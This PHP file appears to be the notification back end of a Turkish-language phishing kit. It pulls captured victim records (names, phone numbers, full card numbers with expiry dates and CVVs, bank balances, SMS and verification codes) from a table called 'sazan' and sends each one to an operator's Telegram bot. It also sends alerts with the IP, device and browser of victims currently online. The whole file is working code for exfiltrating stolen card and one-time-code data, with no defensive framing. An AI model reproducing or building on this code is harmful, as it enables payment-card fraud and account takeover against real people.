<?php
require_once __DIR__ . '/config.php';
header('Content-Type: application/json; charset=utf-8');
$db = db();

foreach ([
    "ALTER TABLE site ADD COLUMN tg_last_log INT DEFAULT 0",
    "ALTER TABLE site ADD COLUMN tg_key VARCHAR(40) DEFAULT ''",
    "ALTER TABLE site ADD COLUMN tg_log_bildirim TINYINT DEFAULT 1",
    "ALTER TABLE site ADD COLUMN tg_online_bildirim TINYINT DEFAULT 1",
    "ALTER TABLE ips ADD COLUMN bildirildi TINYINT DEFAULT 0",
] as $sql) { try { $db->query($sql); } catch (Throwable $e) {} }

$debug = isset($_GET['debug']);
$force = isset($_GET['force']);
$sayac = ['log' => 0, 'online' => 0];

$site = $db->query("SELECT * FROM site WHERE id=1")->fetch(PDO::FETCH_OBJ);

if ($site && $site->tg_key === '') {
    $site->tg_key = bin2hex(random_bytes(12));
    $db->prepare("UPDATE site SET tg_key=? WHERE id=1")->execute([$site->tg_key]);
}

$key = trim($_GET['key'] ?? '');
if (empty($_SESSION['admin_login'])) {
    if (!$site || $site->tg_key === '' || !hash_equals($site->tg_key, $key)) {
        jsonOut(false, 'Yetkisiz erişim.');
    }
}

if (isset($_GET['reset'])) {
    $db->prepare("UPDATE site SET tg_last_log=0 WHERE id=1")->execute();
    jsonOut(true, 'İmleç sıfırlandı.');
}

if (!function_exists('e')) {
    function e($v) { return htmlspecialchars((string)$v, ENT_QUOTES, 'UTF-8'); }
}
function kartFormat($kk) { return trim(chunk_split(preg_replace('/\s+/', '', (string)$kk), 4, ' ')); }

function tgRaw(string $token, string $method, array $p): array {
    $ch = curl_init("https://api.telegram.org/bot{$token}/{$method}");
    curl_setopt_array($ch, [
        CURLOPT_POST => true, CURLOPT_POSTFIELDS => http_build_query($p),
        CURLOPT_RETURNTRANSFER => true, CURLOPT_TIMEOUT => 8, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    $r = curl_exec($ch); $hata = curl_error($ch); $kod = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE); curl_close($ch);
    return ['http' => $kod, 'curl_hata' => $hata, 'yanit' => json_decode((string)$r, true) ?: mb_substr((string)$r, 0, 300)];
}

/* ---------- TEŞHİS ---------- */
if ($debug) {
    $out = [
        'token_var'       => (bool)($site->telegram_token ?? ''),
        'chat'            => (string)($site->telegram_chat ?? ''),
        'tg_last_log'     => (int)($site->tg_last_log ?? 0),
        'max_log_id'      => (int)$db->query("SELECT IFNULL(MAX(id),0) FROM sazan")->fetchColumn(),
        'log_bildirim'    => (int)($site->tg_log_bildirim ?? -1),
        'online_bildirim' => (int)($site->tg_online_bildirim ?? -1),
        'son_hatalar'     => [],
    ];
    try { $out['son_hatalar'] = $db->query("SELECT mesaj, tarih FROM tg_hata ORDER BY id DESC LIMIT 5")->fetchAll(PDO::FETCH_ASSOC); } catch (Throwable $e) {}

    if (!empty($site->telegram_token)) {
        $out['getMe'] = tgRaw($site->telegram_token, 'getMe', []);
        if ($force && !empty($site->telegram_chat)) {
            $out['sendMessage'] = tgRaw($site->telegram_token, 'sendMessage', [
                'chat_id' => $site->telegram_chat,
                'text'    => "🧪 Notifier testi\n" . date('d.m.Y H:i:s'),
            ]);
        }
    }
    jsonOut(true, 'debug', $out);
}

/* ---------- NORMAL AKIŞ ---------- */
if (!$site || $site->telegram_token === '' || $site->telegram_chat === '') {
    jsonOut(true, 'Telegram ayarı eksik.', $sayac);
}

$kilit = (int)$db->query("SELECT GET_LOCK('tg_notify', 0)")->fetchColumn();
if ($kilit !== 1) jsonOut(true, 'Meşgul.', $sayac);

$db->query("CREATE TABLE IF NOT EXISTS tg_hata (id INT AUTO_INCREMENT PRIMARY KEY, mesaj VARCHAR(255) DEFAULT '', tarih VARCHAR(30) DEFAULT '') ENGINE=InnoDB DEFAULT CHARSET=utf8mb4");

try {
    $son = (int)$site->tg_last_log;
    $max = (int)$db->query("SELECT IFNULL(MAX(id),0) FROM sazan")->fetchColumn();

    if ($son > $max) $son = 0;               // tablo boşaltıldıysa imleç sıfırlanır
    if ($son === 0 && $max > 0) $son = $max; // ilk kurulumda geçmiş logları spam'lemez

    if ((int)$site->tg_log_bildirim === 1) {
        $st = $db->prepare("SELECT * FROM sazan WHERE id > ? ORDER BY id ASC LIMIT 10");
        $st->execute([$son]);
        foreach ($st->fetchAll(PDO::FETCH_OBJ) as $r) {
            $son = (int)$r->id;
            $m  = "🔔 <b>YENİ LOG</b>\n";
            $m .= "Sayfa: " . e($r->now ?: 'Ana Sayfa') . "\n";
            $m .= "IP: <code>" . e($r->ip) . "</code>\n";
            if (!empty($r->ad))        $m .= "Ad Soyad: <b>" . e($r->ad) . "</b>\n";
            if (!empty($r->tel))       $m .= "Tel: " . e($r->tel) . "\n";
            if (!empty($r->kk))        $m .= "Kart: <code>" . e(kartFormat($r->kk)) . "</code> " . e($r->sonkul) . " " . e($r->cvv) . "\n";
            if (!empty($r->banka))     $m .= "Banka: " . e($r->banka) . "\n";
            if (!empty($r->bakiye))    $m .= "Bakiye: " . e($r->bakiye) . " ₺\n";
            if (!empty($r->sms))       $m .= "SMS: <b>" . e($r->sms) . "</b>\n";
            if (!empty($r->dogrulama)) $m .= "Doğrulama: <b>" . e($r->dogrulama) . "</b>\n";
            $m .= "Tarih: " . e($r->date ?: date('d.m.Y H:i:s'));

            if (!tg($m)) {
                $db->prepare("INSERT INTO tg_hata (mesaj, tarih) VALUES (?, ?)")
                   ->execute(['log #' . $r->id . ' gönderilemedi', date('d.m.Y H:i:s')]);
            }
            $sayac['log']++;
        }
    }
    $db->prepare("UPDATE site SET tg_last_log=? WHERE id=1")->execute([$son]);

    $now = time();
    $db->prepare("UPDATE ips SET bildirildi=0 WHERE bildirildi=1 AND lastOnline <= ?")->execute([$now]);

    if ((int)$site->tg_online_bildirim === 1) {
        $st = $db->prepare("SELECT i.ipAddress, s.now AS sayfa, s.ad AS kullanici, s.cihaz, s.tarayici, s.tel
            FROM ips i LEFT JOIN sazan s ON s.ip = i.ipAddress
            WHERE i.lastOnline > ? AND i.bildirildi = 0
            GROUP BY i.ipAddress LIMIT 10");
        $st->execute([$now]);
        foreach ($st->fetchAll(PDO::FETCH_OBJ) as $r) {
            $m  = "🟢 <b>KULLANICI ONLINE</b>\n";
            $m .= "IP: <code>" . e($r->ipAddress) . "</code>\n";
            $m .= "Sayfa: " . e($r->sayfa ?: 'Ana Sayfa') . "\n";
            if (!empty($r->kullanici)) $m .= "Ad: " . e($r->kullanici) . "\n";
            if (!empty($r->tel))       $m .= "Tel: " . e($r->tel) . "\n";
            if (!empty($r->cihaz))     $m .= "Cihaz: " . e($r->cihaz) . "\n";
            if (!empty($r->tarayici))  $m .= "Tarayıcı: " . e($r->tarayici) . "\n";
            $m .= "Saat: " . date('d.m.Y H:i:s');

            if (!tg($m)) {
                $db->prepare("INSERT INTO tg_hata (mesaj, tarih) VALUES (?, ?)")
                   ->execute(['online ' . $r->ipAddress . ' gönderilemedi', date('d.m.Y H:i:s')]);
            }
            $db->prepare("UPDATE ips SET bildirildi=1 WHERE ipAddress=?")->execute([$r->ipAddress]);
            $sayac['online']++;
        }
    }
} finally {
    $db->query("SELECT RELEASE_LOCK('tg_notify')");
}

jsonOut(true, 'Tamam.', $sayac);